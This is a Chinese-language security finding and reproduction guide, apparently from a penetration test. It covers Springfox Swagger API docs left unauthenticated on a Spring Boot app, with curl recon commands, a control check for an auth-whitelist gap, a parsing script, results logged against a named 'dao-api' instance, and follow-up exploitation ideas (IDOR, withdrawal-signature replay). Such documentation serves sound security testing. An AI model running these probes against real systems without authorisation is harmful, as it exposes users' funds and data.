# Springfox Swagger 未鉴权暴露全量 APP 端接口文档

## 适用面
Spring Boot + Springfox 应用，文档路径被网关/过滤器错误加入白名单。本文以 `/app` 前缀为例，实际前缀按目标调整（`/`、`/api`、`/app`、`/prod-api` 都见过）。

## 前置条件
- 目标可达；无需账号、token、Cookie。
- 直连：`curl --noproxy '*'`（有本地代理时必须），必要时 `--http1.1`。

## 复现步骤

### Step0 确认文档路径可匿名访问
```bash
BASE='https://<HOST>/app'

# group 列表（同时证明 springfox 存在）
curl -sS --noproxy '*' "$BASE/swagger-resources"

# 全量 OpenAPI
curl -sS --noproxy '*' -o apidocs.json \
  "$BASE/v3/api-docs?group=1.APP%E7%AB%AF%E6%8E%A5%E5%8F%A3"

# UI 页面
curl -sS --noproxy '*' -o /dev/null \
  -w '%{http_code} %{size_download} %{content_type}\n' \
  "$BASE/swagger-ui/index.html"
```
`~/.springfox` 系 3.x 的另两个常见落点：`/swagger-resources`（group 列表）、`/v3/api-docs/swagger-config`、`/swagger-ui.html`。

### Step1 关键对照：证明是白名单遗漏而非全站无鉴权
```bash
curl -sS --noproxy '*' "$BASE/actuator"
# 期望：200 {"success":false,"errCode":401,"errMsg":"Not logged in or login has expired"}

curl -sS --noproxy '*' "$BASE/zzz_nonexistent"
# 期望：同样 401/403
```
判据：
- 文档路径 200 且返回 OpenAPI JSON / Swagger UI HTML；
- 同时 `/actuator` 或随机不存在路径返回 401/403；
- 两者同时成立 = 鉴权白名单遗漏（若所有路径都 200，是应用整体无鉴权，另行定性）。

### Step2 提取接口与数据模型
```bash
python3 - <<'PY'
import json
d = json.load(open('apidocs.json'))
print(d.get('openapi') or d.get('swagger'), d['info']['title'])
print('paths:', len(d['paths']))
for p, methods in d['paths'].items():
    for m, op in methods.items():
        print(m.upper(), p, op.get('summary', ''))
print('schemas:', list(d.get('components', {}).get('schemas', {})))
PY
```

## 本次实例（dao-api，2026-11-10 两次独立复核）
| 请求 | 结果 |
|---|---|
| `GET /app/swagger-resources` | 200，141B，`[{"name":"1.APP端接口","url":"/v3/api-docs?group=1.APP端接口","swaggerVersion":"3.0.0"}]` |
| `GET /app/v3/api-docs?group=1.APP%E7%AB%AF%E6%8E%A5%E5%8F%A3` | 200，application/json，29472B，`{"openapi":"3.0.3","info":{"title":"APP端接口文档",...}}`，paths 24 条（业务接口 22 个，两次统计口径差异以实际 JSON 为准），32 个 schema |
| `GET /app/swagger-ui/index.html` | 200，3129B，Swagger UI HTML（引用 springfox.css） |
| `GET /app/actuator` | 200 `{"success":false,"errCode":401,"errMsg":"Not logged in or login has expired"}` |

文档里直接可见的敏感面（示例）：
- `/app/login/doRegister`（注册）、`/app/withdrawRecord/addWithdrawRecord`（提现）、`/app/file/uploadFile`（上传）
- `WithdrawalReqVo{amount,signature}` —— 提现签名只含金额+签名，提示要审计「签名是否绑定金额/nonce/受益地址」
- `WithdrawPageReqVo{userId,toAddress,status}` —— 列表带 userId/toAddress，提示 IDOR / 越权查单测试点
- `UsersVo{assets,teamAmount,...}`、`RegisterReqVo{address,device,signature,uuid}`

## 判据与常见失败原因
- `/v3/api-docs` 401/403：白名单已修或网关拦截。改试 `/v2/api-docs`、`/swagger-resources`、`/swagger-ui.html`、`/doc.html`、`/v3/api-docs/swagger-config`。
- 404：不是 Springfox 或上下文路径不同；从前端 JS、302 Location 找真实前缀。
- 200 但内容是登录页/代理页：走了代理或 vhost 不对；加 `--noproxy '*'` 并核对 Host。
- group 名必须与 `/swagger-resources` 返回完全一致并做 URL 编码；否则返回空 paths 或 404。
- 文档存在 ≠ 可直接写：先用只读接口验证，写接口用不存在 id 或自建账号，避免污染生产数据。
- HTTP/2 下若 ALB/网关回 505/空体，加 `--http1.1` 再试。

## 后续利用方向（拿到接口地图之后）
1. 按「只读 / 写」分类，逐条做零凭据探测：401/10002 = 有鉴权；200 + 业务数据 = 非预期。
2. 带 userId/toAddress 的查询接口优先做 IDOR（A/B 两个自建账号对打，确认返回他人数据）。
3. 带 signature 的写接口（提现/注册）判断签名是否绑定全部业务字段 + nonce 是否消费（可无限重放 = 另一个洞）。
4. 拿到的字段名直接回喂前端/APP 抓包，交叉确认哪些接口真实在用。